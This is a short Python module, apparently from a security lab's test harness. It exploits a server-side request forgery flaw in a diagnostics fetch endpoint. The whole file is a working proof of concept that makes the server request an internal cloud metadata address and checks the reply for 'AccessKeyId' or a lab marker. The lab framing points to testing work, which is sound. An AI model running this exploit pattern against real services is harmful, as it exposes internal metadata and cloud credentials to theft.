"""V-03 SSRF (CWE-918) — GET /api/v1/diagnostics/fetch?url= fetches any URL server side."""

from __future__ import annotations

from urllib.parse import quote

from common import http

VULN_ID = "V-03"
TITLE = "SSRF"


def exploit(ctx):
    target = ctx.metadata_url
    resp = http(
        "GET",
        ctx.url("/api/v1/diagnostics/fetch?url=" + quote(target, safe="")),
        headers=ctx.auth("driver"),
    )
    if resp.status == 200:
        data = resp.json() or {}
        body = str(data.get("body", ""))
        if "FLEETSEC-LAB-FAKE" in body or "AccessKeyId" in body:
            return True, f"internal metadata stand-in ({target}) reached: {body[:150]}"
        return False, f"fetched {target} but no metadata content: {body[:100]}"
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
